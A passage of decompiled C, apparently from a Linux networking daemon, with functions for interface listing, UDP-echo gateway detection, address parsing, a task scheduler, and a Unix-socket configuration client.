            sockcpy(*(undefined4 *)(local_10 + 0x1c),*(undefined4 *)(local_18 + 0x1c));
          }
          break;
        }
      }
    }
    free_ifi_info(pcVar1);
    local_1c = local_10;
  }
  return local_1c;
}



/* FUNCTION print_ifi_info @ 080619b3 */

void print_ifi_info(char *param_1)

{
  char *pcVar1;
  
  pcVar1 = param_1;
  printf("%s: < ",param_1);
  if ((*(ushort *)(param_1 + 0x1a) & 1) != 0) {
    printf("UP ",pcVar1);
  }
  if ((*(ushort *)(param_1 + 0x1a) & 2) != 0) {
    printf("BCAST ",pcVar1);
  }
  if ((*(ushort *)(param_1 + 0x1a) & 0x1000) != 0) {
    printf("MCAST ",pcVar1);
  }
  if ((*(ushort *)(param_1 + 0x1a) & 8) != 0) {
    printf("LOOP ",pcVar1);
  }
  if ((*(ushort *)(param_1 + 0x1a) & 0x10) != 0) {
    printf("P2P ");
  }
  printf(">\n");
  if (*(int *)(param_1 + 0x1c) != 0) {
    pcVar1 = (char *)sock_ntop_host(*(int *)(param_1 + 0x1c),0x10);
    printf("\tIP addr: %s\n",pcVar1);
  }
  if (*(int *)(param_1 + 0x24) != 0) {
    pcVar1 = (char *)sock_ntop_host(*(int *)(param_1 + 0x24),0x10);
    printf("\tBroadcast addr: %s\n",pcVar1);
  }
  if (*(int *)(param_1 + 0x28) != 0) {
    pcVar1 = (char *)sock_ntop_host(*(int *)(param_1 + 0x28),0x10);
    printf("\tDestination addr: %s\n",pcVar1);
  }
  if (*(int *)(param_1 + 0x20) != 0) {
    pcVar1 = (char *)sock_ntop_host(*(int *)(param_1 + 0x20),0x10);
    printf("\tSubnet mask: %s\n",pcVar1);
  }
  return;
}



/* FUNCTION echo_gateway_addr @ 08061b22 */

undefined1 * echo_gateway_addr(undefined4 param_1,uint param_2)

{
  int iVar1;
  size_t sVar2;
  char *pcVar3;
  ssize_t sVar4;
  sockaddr *__addr;
  socklen_t __addr_len;
  undefined1 *local_a4;
  socklen_t local_a0;
  char local_9c [12];
  undefined1 auStack_90 [4];
  undefined1 auStack_8c [20];
  int local_78;
  pollfd local_74;
  timeval local_6c;
  undefined4 local_60;
  char local_5c [32];
  int local_3c;
  char *local_38;
  int local_34;
  int local_30;
  sockaddr local_2c;
  sockaddr local_1c;
  
  local_34 = 8;
  local_38 = (char *)0x0;
  local_3c = 0x3a;
  iVar1 = is_valid_addr(gwaddr_18,0x10);
  if (iVar1 != 0) {
    gettimeofday(&local_6c,(__timezone_ptr_t)0x0);
    if (local_6c.tv_sec - last_19 < 0x3d) {
      return gwaddr_18;
    }
    bzero(gwaddr_18,0x10);
  }
  if (param_2 < 0x10) {
    logfail(0,"echo_gateway_addr","net.c",0x396);
    local_a4 = (undefined1 *)0x0;
  }
  else {
    local_38 = getenv("ECHOSVR_ADDR");
    if (((local_38 == (char *)0x0) || (*local_38 == '\0')) &&
       ((local_38 = getenv("GKADDR"), local_38 == (char *)0x0 || (*local_38 == '\0')))) {
      local_38 = "202.96.136.145";
    }
    sVar2 = strlen(local_38);
    memcpy(local_5c,local_38,sVar2 + 1);
    local_38 = local_5c;
    pcVar3 = strchr(local_38,local_3c);
    if (pcVar3 == (char *)0x0) {
      strcat(local_38,":54210");
    }
    local_60 = 0x10;
    iVar1 = sock_aton(local_38,&local_1c,&local_60);
    if (iVar1 < 0) {
      dlog(0,"echo_gateway_addr","net.c",0x3af,"echo server address is not correct.");
      local_a4 = (undefined1 *)0x0;
    }
    else {
      dlog(0,"echo_gateway_addr","net.c",0x3b3,"Echo addr: %s\n",local_38);
      local_2c.sa_family = 2;
      local_2c.sa_data[2] = '\0';
      local_2c.sa_data[3] = '\0';
      local_2c.sa_data[4] = '\0';
      local_2c.sa_data[5] = '\0';
      local_2c.sa_data._0_2_ = htons(0);
      local_30 = udp_bind(0xffffffff,&local_2c,0x10);
      if (local_30 < 0) {
        logsyserr(0,"echo_gateway_addr","net.c",0x3ba);
        local_a4 = (undefined1 *)0x0;
      }
      else {
LAB_08061d38:
        do {
          do {
            local_34 = local_34 + -1;
            if (local_34 == -1) {
LAB_08061ee3:
              close(local_30);
              return (undefined1 *)0x0;
            }
            __addr_len = 0x10;
            __addr = &local_1c;
            iVar1 = 0;
            sVar2 = strlen(req_17);
            sVar4 = sendto(local_30,req_17,sVar2,iVar1,__addr,__addr_len);
            if (sVar4 < 0) {
              logsyserr(0,"echo_gateway_addr","net.c",0x3c3);
              goto LAB_08061ee3;
            }
            local_74.fd = local_30;
            local_74.events = 1;
            local_78 = poll(&local_74,1,0xfa);
            if (local_78 < 0) {
              logsyserr(0,"echo_gateway_addr","net.c",0x3ca);
              goto LAB_08061ee3;
            }
            if (local_78 < 1) {
              logfail(0,"echo_gateway_addr","net.c",0x3e3);
              goto LAB_08061d38;
            }
          } while ((local_74.revents & 1U) == 0);
          local_a0 = 0x10;
          sVar4 = recvfrom(local_30,local_9c,0x14,0,&local_2c,&local_a0);
          if (sVar4 < 0) {
            logsyserr(0,"echo_gateway_addr","net.c",0x3d4);
            goto LAB_08061ee3;
          }
          iVar1 = strncmp(local_9c,"ECHOGWADDRRP",0xc);
        } while (iVar1 != 0);
        gwaddr_18._0_2_ = 2;
        memcpy(gwaddr_18 + 4,auStack_90,4);
        memcpy(gwaddr_18 + 2,auStack_8c,2);
        close(local_30);
        local_a4 = gwaddr_18;
      }
    }
  }
  return local_a4;
}



/* FUNCTION trace_gateway_addr @ 08061f03 */

undefined1 * trace_gateway_addr(short *param_1)

{
  undefined4 uVar1;
  undefined1 *local_28;
  undefined4 local_24;
  undefined4 local_20;
  short *local_1c;
  long local_18;
  int local_14;
  int local_10;
  char *local_c;
  char *local_8;
  
  if (*param_1 == 2) {
    memset(gst_gate_sockaddr_in_21,0,0x10);
    local_1c = param_1;
    local_20 = *(undefined4 *)(param_1 + 2);
    local_8 = getenv("GATE_METRIC");
    if (local_8 == (char *)0x0) {
      local_10 = 0;
    }
    else {
      local_10 = atoi(local_8);
    }
    local_c = getenv("GATE_TIMEOUT");
    if (local_c == (char *)0x0) {
      local_18 = 3000;
    }
    else {
      local_18 = atol(local_c);
    }
    local_14 = get_gate_addr(local_20,local_10 + 1,local_18,&local_24);
    if (local_14 == 0) {
      gst_gate_sockaddr_in_21._0_2_ = 2;
      gst_gate_sockaddr_in_21._4_4_ = local_24;
      uVar1 = sock_ntop_host(gst_gate_sockaddr_in_21,0x10);
      dlog(0,"trace_gateway_addr","net.c",0x428,&DAT_0806628b,uVar1);
      local_28 = gst_gate_sockaddr_in_21;
    }
    else {
      dlog(0,"trace_gateway_addr","net.c",0x421,"failed: %d",local_14);
      local_28 = (undefined1 *)0x0;
    }
  }
  else {
    logfail(0,"trace_gateway_addr","net.c",0x405);
    local_28 = (undefined1 *)0x0;
  }
  return local_28;
}



/* FUNCTION detect_gateway_addr @ 0806205b */

int detect_gateway_addr(undefined4 param_1,undefined4 param_2)

{
  int local_8;
  
  local_8 = echo_gateway_addr(param_1,param_2);
  if ((local_8 == 0) && (local_8 = trace_gateway_addr(param_1,param_2), local_8 == 0)) {
    return 0;
  }
  return local_8;
}



/* FUNCTION getifaddr @ 080620a9 */

undefined4 getifaddr(char *param_1,undefined4 param_2,int *param_3)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 local_38;
  char local_2c [16];
  undefined1 auStack_1c [24];
  
  iVar1 = socket(0x11,2,0);
  if (iVar1 < 0) {
    logfail(0,"getifaddr","net.c",0x441);
    local_38 = 0xffffffff;
  }
  else {
    strncpy(local_2c,param_1,0x10);
    iVar1 = ioctl(iVar1,0x8915,local_2c);
    if (iVar1 < 0) {
      dlog(0,"getifaddr","net.c",0x449,"Bad device name: %s (%m)",param_1);
      local_38 = 0;
    }
    else {
      uVar2 = socklen(auStack_1c);
      iVar1 = sockncpy(param_2,*param_3,auStack_1c,uVar2);
      if (iVar1 < 0) {
        logfail(0,"getifaddr","net.c",0x44e);
        local_38 = 0xffffffff;
      }
      else {
        *param_3 = iVar1;
        local_38 = 0;
      }
    }
  }
  return local_38;
}



/* FUNCTION getsockifaddr @ 080621b8 */

undefined4 getsockifaddr(int param_1,sa_family_t *param_2,size_t *param_3)

{
  int iVar1;
  char *pcVar2;
  undefined4 uVar3;
  int iVar4;
  undefined4 local_9c;
  socklen_t local_90;
  sockaddr local_8c [8];
  
  local_90 = 0x80;
  iVar1 = getsockname(param_1,local_8c,&local_90);
  if (iVar1 < 0) {
    logfail(0,"getsockifaddr","net.c",0x45e);
    local_9c = 0xffffffff;
  }
  else if (local_8c[0].sa_family == 2) {
    if (local_8c[0].sa_data._2_4_ == 0) {
      pcVar2 = getenv("USE_INTERFACE");
      if (pcVar2 == (char *)0x0) {
        iVar1 = is_valid_addr(param_2,*param_3);
        if (iVar1 == 0) {
          bzero(param_2,*param_3);
          *param_2 = local_8c[0].sa_family;
        }
        iVar1 = ifi_select(param_1,param_2);
        if (iVar1 == 0) {
          logfail(0,"getsockifaddr","net.c",0x489);
          return 0xffffffff;
        }
        uVar3 = socklen(*(undefined4 *)(iVar1 + 0x1c));
        iVar4 = sockncpy(param_2,*param_3,*(undefined4 *)(iVar1 + 0x1c),uVar3);
        if (iVar4 < 0) {
          free_ifi_info(iVar1);
          logfail(0,"getsockifaddr","net.c",0x48f);
          return 0xffffffff;
        }
        free_ifi_info(iVar1);
      }
      else {
        iVar1 = getifaddr(pcVar2,param_2,param_3);
        if (iVar1 < 0) {
          logfail(0,"getsockifaddr","net.c",0x474);
          return 0xffffffff;
        }
        iVar1 = getsockport(local_8c);
        if (iVar1 < 1) {
          uVar3 = socklen(local_8c);
          uVar3 = sock_ntop_host(local_8c,uVar3);
          dlog(0,"getsockifaddr","net.c",0x47d,"cannot get sockport: %s",uVar3);
        }
        else {
          dlog(0,"getsockifaddr","net.c",0x479,"port=%d",iVar1);
          setsockport(param_2,iVar1);
        }
      }
      local_9c = 0;
    }
    else {
      iVar1 = sockncpy(param_2,*param_3,local_8c,0x10);
      if (iVar1 < 0) {
        logfail(0,"getsockifaddr","net.c",0x466);
        local_9c = 0xffffffff;
      }
      else {
        local_9c = 0;
      }
    }
  }
  else {
    local_9c = 0xffffffff;
  }
  return local_9c;
}



/* FUNCTION parse_ipv4_addr @ 080624a8 */

undefined4 parse_ipv4_addr(char *param_1,undefined2 *param_2)

{
  uint16_t uVar1;
  ushort **ppuVar2;
  long lVar3;
  int *piVar4;
  int local_1c;
  uint16_t local_12;
  undefined1 local_10 [4];
  char *local_c;
  
  local_12 = 0;
  ppuVar2 = __ctype_b_loc();
  if (((*ppuVar2)[*param_1] & 0x2000) != 0) {
    param_1 = param_1 + 1;
  }
  for (local_1c = 0; local_1c < 4; local_1c = local_1c + 1) {
    lVar3 = strtol(param_1,&local_c,10);
    if ((param_1 == local_c) || (piVar4 = __errno_location(), *piVar4 == 0x22)) {
      return 0xffffffff;
    }
    if ((((local_1c < 3) && (*local_c != '.')) || (lVar3 < 0)) || (0xff < lVar3)) {
      return 0xffffffff;
    }
    param_1 = local_c + 1;
    local_10[local_1c] = (char)lVar3;
  }
  if (*local_c == ':') {
    lVar3 = strtol(param_1,&local_c,10);
    if ((param_1 == local_c) || (piVar4 = __errno_location(), *piVar4 == 0x22)) {
      return 0xffffffff;
    }
    if ((lVar3 < 0) || (0xffff < lVar3)) {
      return 0xffffffff;
    }
    local_12 = (uint16_t)lVar3;
  }
  *param_2 = 2;
  memcpy(param_2 + 2,local_10,4);
  uVar1 = htons(local_12);
  param_2[1] = uVar1;
  return 0;
}



/* FUNCTION socket_init @ 0806260b */

int socket_init(uint16_t param_1)

{
  int iVar1;
  int local_34;
  sockaddr local_2c;
  undefined4 local_18;
  int local_14;
  uint16_t local_e;
  
  local_e = param_1;
  local_18 = 1;
  local_14 = socket(2,2,0x11);
  if (local_14 < 0) {
    logsyserr(0,"socket_init","net_utils.c",0x40);
    local_34 = -1;
  }
  else {
    bzero(&local_2c,0x10);
    local_2c.sa_family = 2;
    local_2c.sa_data._0_2_ = htons(local_e);
    local_2c.sa_data._2_4_ = htonl(0);
    iVar1 = setsockopt(local_14,1,2,&local_18,4);
    if (iVar1 < 0) {
      close(local_14);
      local_34 = -1;
    }
    else {
      iVar1 = bind(local_14,&local_2c,0x10);
      if (iVar1 < 0) {
        logsyserr(0,"socket_init","net_utils.c",0x50);
        close(local_14);
        local_34 = -1;
      }
      else {
        local_34 = local_14;
      }
    }
  }
  return local_34;
}



/* FUNCTION scheduler_init @ 08062724 */

void scheduler_init(void *param_1)

{
  bzero(param_1,8);
  return;
}



/* FUNCTION scheduler_release @ 0806273c */

void scheduler_release(int *param_1)

{
  void *pvVar1;
  void *local_8;
  
  if (*param_1 != 0) {
    stop_timer(*param_1);
  }
  local_8 = (void *)param_1[1];
  while (local_8 != (void *)0x0) {
    pvVar1 = *(void **)((int)local_8 + 0xc);
    free(local_8);
    local_8 = pvVar1;
  }
  return;
}



/* FUNCTION scheduler_callback @ 0806278a */

void scheduler_callback(int param_1)

{
  code *pcVar1;
  undefined4 uVar2;
  int iVar3;
  
  if (*(int *)(param_1 + 4) == 0) {
    scheduler_disable(param_1);
  }
  else {
    iVar3 = *(int *)(param_1 + 4);
    *(undefined4 *)(param_1 + 4) = *(undefined4 *)(iVar3 + 0xc);
    pcVar1 = *(code **)(iVar3 + 8);
    uVar2 = *(undefined4 *)(iVar3 + 4);
    iVar3 = log_function_enter(pcVar1);
    if (iVar3 != 0) {
      (*pcVar1)(uVar2);
    }
    log_function_exit(pcVar1);
    if (*(int *)(param_1 + 4) == 0) {
      scheduler_disable(param_1);
    }
  }
  return;
}



/* FUNCTION scheduler_enable @ 08062817 */

undefined4 scheduler_enable(int *param_1)

{
  int iVar1;
  undefined4 uVar2;
  
  if (*param_1 == 0) {
    iVar1 = _create_timer(0,param_1,scheduler_callback,"scheduler_callback");
    *param_1 = iVar1;
    if (*param_1 == 0) {
      return 0xffffffff;
    }
  }
  uVar2 = start_timer(*param_1,0xffffffff);
  return uVar2;
}



/* FUNCTION scheduler_disable @ 0806286e */

undefined4 scheduler_disable(int *param_1)

{
  if (*param_1 != 0) {
    stop_timer(*param_1);
  }
  return 0;
}



/* FUNCTION scheduler_add_task @ 08062893 */

undefined4 scheduler_add_task(int param_1,int param_2,int param_3,int param_4)

{
  int *__s;
  undefined4 local_10;
  int *local_c;
  
  scheduler_delete_task(param_1,param_2,param_3);
  __s = malloc(0x60);
  if (__s == (int *)0x0) {
    local_10 = 0xffffffff;
  }
  else {
    memset(__s,0,0x60);
    __s[1] = param_2;
    __s[2] = param_3;
    *__s = param_4;
    bzero(__s + 4,0x50);
    btrace(__s + 4,0x14);
    local_c = *(int **)(param_1 + 4);
    if ((local_c == (int *)0x0) || (param_4 < *local_c)) {
      __s[3] = *(int *)(param_1 + 4);
      *(int **)(param_1 + 4) = __s;
      if (local_c == (int *)0x0) {
        scheduler_enable(param_1);
      }
    }
    else {
      for (; local_c[3] != 0; local_c = (int *)local_c[3]) {
        if (*(int *)local_c[3] < param_4) {
          __s[3] = local_c[3];
          local_c[3] = (int)__s;
          return 0;
        }
      }
      local_c[3] = (int)__s;
      __s[3] = 0;
    }
    local_10 = 0;
  }
  return local_10;
}



/* FUNCTION scheduler_delete_task @ 080629c8 */

undefined4 scheduler_delete_task(int param_1,int param_2,int param_3)

{
  void *__ptr;
  undefined4 local_10;
  void *local_8;
  
  local_8 = *(void **)(param_1 + 4);
  if (local_8 == (void *)0x0) {
    local_10 = 0xffffffff;
  }
  else if ((*(int *)((int)local_8 + 4) == param_2) && (*(int *)((int)local_8 + 8) == param_3)) {
    *(undefined4 *)(param_1 + 4) = *(undefined4 *)((int)local_8 + 0xc);
    free(local_8);
    local_10 = 0;
  }
  else {
    for (; *(int *)((int)local_8 + 0xc) != 0; local_8 = *(void **)((int)local_8 + 0xc)) {
      if ((*(int *)(*(int *)((int)local_8 + 0xc) + 4) == param_2) &&
         (*(int *)(*(int *)((int)local_8 + 0xc) + 8) == param_3)) {
        __ptr = *(void **)((int)local_8 + 0xc);
        *(undefined4 *)((int)local_8 + 0xc) = *(undefined4 *)((int)__ptr + 0xc);
        free(__ptr);
        return 0;
      }
    }
    local_10 = 0xffffffff;
  }
  return local_10;
}



/* FUNCTION scheduler_delete_all @ 08062a88 */

void scheduler_delete_all(int param_1,int param_2)

{
  void *pvVar1;
  int local_8;
  
  while ((*(int *)(param_1 + 4) != 0 && (*(int *)(*(int *)(param_1 + 4) + 4) == param_2))) {
    pvVar1 = *(void **)(param_1 + 4);
    *(undefined4 *)(param_1 + 4) = *(undefined4 *)((int)pvVar1 + 0xc);
    free(pvVar1);
  }
  local_8 = *(int *)(param_1 + 4);
  if (local_8 != 0) {
    while (*(int *)(local_8 + 0xc) != 0) {
      if (*(int *)(*(int *)(local_8 + 0xc) + 4) == param_2) {
        pvVar1 = *(void **)(local_8 + 0xc);
        *(undefined4 *)(local_8 + 0xc) = *(undefined4 *)((int)pvVar1 + 0xc);
        free(pvVar1);
      }
      else {
        local_8 = *(int *)(local_8 + 0xc);
      }
    }
  }
  return;
}



/* FUNCTION schedule_task @ 08062b22 */

void schedule_task(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  scheduler_add_task(&__app_thread_scheduler,param_1,param_2,param_3);
  return;
}



/* FUNCTION cancel_task @ 08062b40 */

void cancel_task(undefined4 param_1,undefined4 param_2)

{
  scheduler_delete_task(&__app_thread_scheduler,param_1,param_2);
  return;
}



/* FUNCTION cancel_all_task @ 08062b5e */

void cancel_all_task(undefined4 param_1)

{
  scheduler_delete_all(&__app_thread_scheduler,param_1);
  return;
}



/* FUNCTION socklen @ 08062b7c */

undefined4 socklen(short *param_1)

{
  undefined4 local_8;
  
  if (*param_1 == 1) {
    local_8 = 0x6e;
  }
  else if (*param_1 == 2) {
    local_8 = 0x10;
  }
  else {
    local_8 = 0x10;
  }
  return local_8;
}



/* FUNCTION getsockport @ 08062bb7 */

uint getsockport(short *param_1)

{
  uint16_t uVar1;
  uint local_10;
  
  if (*param_1 == 2) {
    uVar1 = ntohs(param_1[1]);
    local_10 = (uint)uVar1;
  }
  else {
    local_10 = 0xffffffff;
  }
  return local_10;
}



/* FUNCTION setsockport @ 08062bff */

undefined4 setsockport(short *param_1,undefined4 param_2)

{
  uint16_t uVar1;
  undefined4 local_10;
  
  if (*param_1 == 2) {
    uVar1 = htons((uint16_t)param_2);
    param_1[1] = uVar1;
    local_10 = param_2;
  }
  else {
    local_10 = 0xffffffff;
  }
  return local_10;
}



/* FUNCTION sockcmp @ 08062c4b */

int sockcmp(short *param_1,short *param_2)

{
  size_t __n;
  int local_8;
  
  if (*param_1 == *param_2) {
    __n = socklen(param_1);
    local_8 = memcmp(param_1,param_2,__n);
  }
  else {
    local_8 = -1;
  }
  return local_8;
}



/* FUNCTION sockcpy @ 08062c8d */

size_t sockcpy(void *param_1,void *param_2)

{
  int iVar1;
  size_t local_c;
  
  iVar1 = is_valid_addr(param_2,0);
  if (iVar1 == 0) {
    local_c = 0xffffffff;
  }
  else {
    local_c = socklen(param_2);
    memcpy(param_1,param_2,local_c);
  }
  return local_c;
}



/* FUNCTION sockncpy @ 08062cdd */

uint sockncpy(void *param_1,uint param_2,void *param_3,undefined4 param_4)

{
  int iVar1;
  uint local_8;
  
  iVar1 = is_valid_addr(param_3,param_4);
  if (iVar1 == 0) {
    local_8 = 0xffffffff;
  }
  else {
    local_8 = socklen(param_3);
    if (param_2 < local_8) {
      local_8 = 0xffffffff;
    }
    else {
      memcpy(param_1,param_3,local_8);
    }
  }
  return local_8;
}



/* FUNCTION sock_ntop_host @ 08062d3f */

undefined1 * sock_ntop_host(short *param_1)

{
  uint16_t uVar1;
  char *pcVar2;
  undefined1 *local_24;
  char local_1c [24];
  
  if (*param_1 == 2) {
    pcVar2 = inet_ntop(2,param_1 + 2,str_0,0x80);
    if (pcVar2 == (char *)0x0) {
      local_24 = (undefined1 *)0x0;
    }
    else {
      uVar1 = ntohs(param_1[1]);
      if (uVar1 != 0) {
        uVar1 = ntohs(param_1[1]);
        snprintf(local_1c,7,":%d",(uint)uVar1);
        strcat(str_0,local_1c);
      }
      local_24 = str_0;
    }
  }
  else {
    local_24 = (undefined1 *)0x0;
  }
  return local_24;
}



/* FUNCTION parse_ipv4_addr @ 08062dee */

undefined4 parse_ipv4_addr(char *param_1,undefined2 *param_2)

{
  uint16_t uVar1;
  ushort **ppuVar2;
  long lVar3;
  int *piVar4;
  int local_1c;
  uint16_t local_12;
  undefined1 local_10 [4];
  char *local_c;
  
  local_12 = 0;
  ppuVar2 = __ctype_b_loc();
  if (((*ppuVar2)[*param_1] & 0x2000) != 0) {
    param_1 = param_1 + 1;
  }
  for (local_1c = 0; local_1c < 4; local_1c = local_1c + 1) {
    lVar3 = strtol(param_1,&local_c,10);
    if ((param_1 == local_c) || (piVar4 = __errno_location(), *piVar4 == 0x22)) {
      return 0xffffffff;
    }
    if ((((local_1c < 3) && (*local_c != '.')) || (lVar3 < 0)) || (0xff < lVar3)) {
      return 0xffffffff;
    }
    param_1 = local_c + 1;
    local_10[local_1c] = (char)lVar3;
  }
  if (*local_c == ':') {
    lVar3 = strtol(param_1,&local_c,10);
    if ((param_1 == local_c) || (piVar4 = __errno_location(), *piVar4 == 0x22)) {
      return 0xffffffff;
    }
    if ((lVar3 < 0) || (0xffff < lVar3)) {
      return 0xffffffff;
    }
    local_12 = (uint16_t)lVar3;
  }
  *param_2 = 2;
  memcpy(param_2 + 2,local_10,4);
  uVar1 = htons(local_12);
  param_2[1] = uVar1;
  return 0;
}



/* FUNCTION sock_aton @ 08062f51 */

undefined4 sock_aton(undefined4 param_1,void *param_2,uint *param_3)

{
  int iVar1;
  undefined4 local_90;
  undefined1 local_8c [136];
  
  iVar1 = parse_ipv4_addr(param_1,local_8c);
  if (iVar1 == 0) {
    if (*param_3 < 0x10) {
      local_90 = 0xffffffff;
    }
    else {
      memcpy(param_2,local_8c,0x10);
      local_90 = 0;
    }
  }
  else {
    local_90 = 0xffffffff;
  }
  return local_90;
}



/* FUNCTION is_valid_addr @ 08062fbc */

undefined4 is_valid_addr(short *param_1,uint param_2)

{
  undefined4 local_8;
  
  if (*param_1 == 2) {
    if ((param_2 == 0) || (0xf < param_2)) {
      local_8 = 1;
    }
    else {
      logfail(0,"is_valid_addr","sockaddr.c",0xb4);
      local_8 = 0;
    }
  }
  else {
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION is_multicast_addr @ 08063012 */

undefined4 is_multicast_addr(short *param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 local_c;
  undefined4 local_8;
  
  iVar1 = is_valid_addr(param_1,param_2);
  if (iVar1 == 0) {
    local_8 = 0xffffffff;
  }
  else if (*param_1 == 2) {
    local_c = 0;
    if ((0xdf < *(byte *)(param_1 + 2)) && (*(byte *)(param_1 + 2) < 0xf0)) {
      local_c = 1;
    }
    local_8 = local_c;
  }
  else {
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION unix_bind @ 08063080 */

int unix_bind(char *param_1)

{
  int *piVar1;
  char *param2;
  size_t __n;
  int iVar2;
  int local_84;
  sockaddr local_7c [7];
  
  local_84 = socket(1,2,0);
  if (local_84 < 0) {
    piVar1 = __errno_location();
    param2 = strerror(*piVar1);
    fprintf(stderr,"unix_bind(): %s\n",param2);
    local_84 = -1;
  }
  else {
    bzero(local_7c,0x6e);
    local_7c[0].sa_family = 1;
    if (*param_1 == '\0') {
      __n = strlen(param_1 + 1);
      memcpy(local_7c[0].sa_data + 1,param_1 + 1,__n);
    }
    else {
      unlink(param_1);
      strncpy(local_7c[0].sa_data,param_1,0x6b);
    }
    iVar2 = bind(local_84,local_7c,0x6e);
    if (iVar2 != 0) {
      close(local_84);
      local_84 = -1;
    }
  }
  return local_84;
}



/* FUNCTION syscfg_p_write @ 08063186 */

ssize_t syscfg_p_write(void *param_1,size_t param_2)

{
  __pid_t param2;
  ssize_t local_40;
  char local_3c;
  char acStack_3b [43];
  ssize_t local_10;
  
  if (client_sock < 0) {
    bzero(&local_3c,0x1e);
    param2 = getpid();
    sprintf(acStack_3b,".syscfg-client-%d",param2);
    client_sock = unix_bind(&local_3c);
    if (client_sock < 0) {
      unlink(&local_3c);
      return -1;
    }
  }
  local_40 = sendto(client_sock,param_1,param_2,0x100,(sockaddr *)&syscfg_svr_addr,0x6e);
  if (local_40 < 1) {
    local_10 = local_40;
    close(client_sock);
    client_sock = -1;
    local_40 = -1;
  }
  return local_40;
}



/* FUNCTION syscfg_p_read @ 08063257 */

ssize_t syscfg_p_read(void *param_1,size_t param_2)

{
  ssize_t local_94;
  socklen_t local_90;
  sockaddr local_8c [7];
  ssize_t local_10;
  
  local_90 = 0x6e;
  if (client_sock < 0) {
    local_94 = -1;
  }
  else {
    bzero(param_1,param_2);
    local_94 = recvfrom(client_sock,param_1,param_2,0x100,local_8c,&local_90);
    if (local_94 < 0) {
      local_10 = local_94;
      close(client_sock);
      client_sock = -1;
      local_94 = 0;
    }
  }
  return local_94;
}



/* FUNCTION getsyscfg @ 080632fb */

char * getsyscfg(char *param_1)

{
  int iVar1;
  char *local_c;
  
  bzero(&buf,0x200);
  iVar1 = snprintf(&buf,0x22,"?%s",param_1);
  iVar1 = syscfg_p_write(&buf,iVar1);
  if (iVar1 < 0) {
    local_c = getenv(param_1);
  }
  else {
    iVar1 = syscfg_p_read(&buf,0x1ff);
    if (iVar1 < 0) {
      local_c = (char *)0x0;
    }
    else if (buf == '>') {
      (&buf)[iVar1] = 0;
      local_c = &DAT_0806bce1;
    }
    else {
      local_c = (char *)0x0;
    }
  }
  return local_c;
}



/* FUNCTION get_syscfg @ 080633ac */

void get_syscfg(char *param_1,undefined1 param_2)

{
  char local_10c [264];
  
  vsnprintf(local_10c,0xff,param_1,&param_2);
  getsyscfg(local_10c);
  return;
}



/* FUNCTION setsyscfg @ 080633ef */

int setsyscfg(char *param_1,char *param_2)

{
  int iVar1;
  int local_c;
  
  iVar1 = snprintf(&buf,0x200,"%s=%s",param_1,param_2);
  iVar1 = syscfg_p_write(&buf,iVar1);
  if (iVar1 < 0) {
    local_c = setenv(param_1,param_2,1);
  }
  else {
    syscfg_p_read(&buf,0x200);
    iVar1 = strncmp(&buf,"!OK",3);
    if (iVar1 == 0) {
      local_c = 0;
    }
    else {
      local_c = -1;
    }
  }
  return local_c;
}



/* FUNCTION syscfg_enum @ 0806348c */

undefined4 syscfg_enum(code *param_1,undefined4 param_2)

{
  bool bVar1;
  int iVar2;
  char *pcVar3;
  char *local_c;
  
  bVar1 = false;
  iVar2 = syscfg_p_write("%list",5);
  if (-1 < iVar2) {
    while (iVar2 = syscfg_p_read(&buf,0x1ff), -1 < iVar2) {
      (&buf)[iVar2] = 0;
      iVar2 = strcmp("!OK",&buf);
      if (iVar2 == 0) {
        return 0;
      }
      if ((buf == '>') && (!bVar1)) {
        pcVar3 = strchr(&DAT_0806bce1,0x3d);
        if (pcVar3 == (char *)0x0) {
          return 0xffffffff;
        }
        *pcVar3 = '\0';
        local_c = pcVar3 + 1;
        if (*local_c == '\"') {
          local_c = pcVar3 + 2;
          pcVar3 = strchr(local_c,0x22);
          if (pcVar3 != (char *)0x0) {
            *pcVar3 = '\0';
          }
        }
        iVar2 = (*param_1)(param_2,&DAT_0806bce1,local_c);
        if (iVar2 != 0) {
          bVar1 = true;
        }
      }
    }
  }
  return 0xffffffff;
}



/* FUNCTION syscfg_apply @ 080635c1 */

undefined4 syscfg_apply(void)

{
  int iVar1;
  undefined4 local_c;
  
  iVar1 = sprintf(&buf,"%%apply");
  iVar1 = syscfg_p_write(&buf,iVar1);
  if (iVar1 < 0) {
    fprintf(stderr,"write failed!\n");
    local_c = 0xffffffff;
  }
  else {
    syscfg_p_read(&buf,0x200);
    iVar1 = strncmp(&buf,"!OK",3);
    if (iVar1 == 0) {
      local_c = 0;
    }
    else {
      local_c = 0xffffffff;
    }
  }
  return local_c;
}



/* FUNCTION syscfg_save @ 0806365a */

undefined4 syscfg_save(void)

{
  int iVar1;
  undefined4 local_c;
  
  iVar1 = sprintf(&buf,"%%save");
  iVar1 = syscfg_p_write(&buf,iVar1);
  if (iVar1 < 0) {
    fprintf(stderr,"write failed!\n");
    local_c = 0xffffffff;
  }
  else {
    syscfg_p_read(&buf,0x200);
    iVar1 = strncmp(&buf,"!OK",3);
    if (iVar1 == 0) {
      local_c = 0;
    }
    else {
      local_c = 0xffffffff;
    }
  }
  return local_c;
}



/* FUNCTION syscfg_reset @ 080636f3 */

undefined4 syscfg_reset(void)

{
  int iVar1;
  undefined4 local_c;
  
  iVar1 = sprintf(&buf,"%%reset");
  iVar1 = syscfg_p_write(&buf,iVar1);
  if (iVar1 < 0) {
    fprintf(stderr,"write failed!\n");
    local_c = 0xffffffff;
  }
  else {
    syscfg_p_read(&buf,0x200);
    iVar1 = strncmp(&buf,"!OK",3);
    if (iVar1 == 0) {
      local_c = 0;
    }
    else {
      local_c = 0xffffffff;
    }
  }
  return local_c;
}



/* FUNCTION syscfg_reload @ 0806378c */

undefined4 syscfg_reload(void)

{
  int iVar1;
  undefined4 local_c;
  
  iVar1 = sprintf(&buf,"%%reload");
  iVar1 = syscfg_p_write(&buf,iVar1);
  if (iVar1 < 0) {
    fprintf(stderr,"write failed!\n");
    local_c = 0xffffffff;
  }
  else {
    syscfg_p_read(&buf,0x200);
    iVar1 = strncmp(&buf,"!OK",3);
    if (iVar1 == 0) {
      local_c = 0;
    }
    else {
      local_c = 0xffffffff;
    }
  }
  return local_c;
}



/* FUNCTION tvcmp @ 08063828 */

undefined4 tvcmp(int param_1,int param_2,int param_3,int param_4)

{
  undefined4 local_8;
  
  if (param_3 < param_1) {
    local_8 = 1;
  }
  else if (param_1 < param_3) {
    local_8 = 0xffffffff;
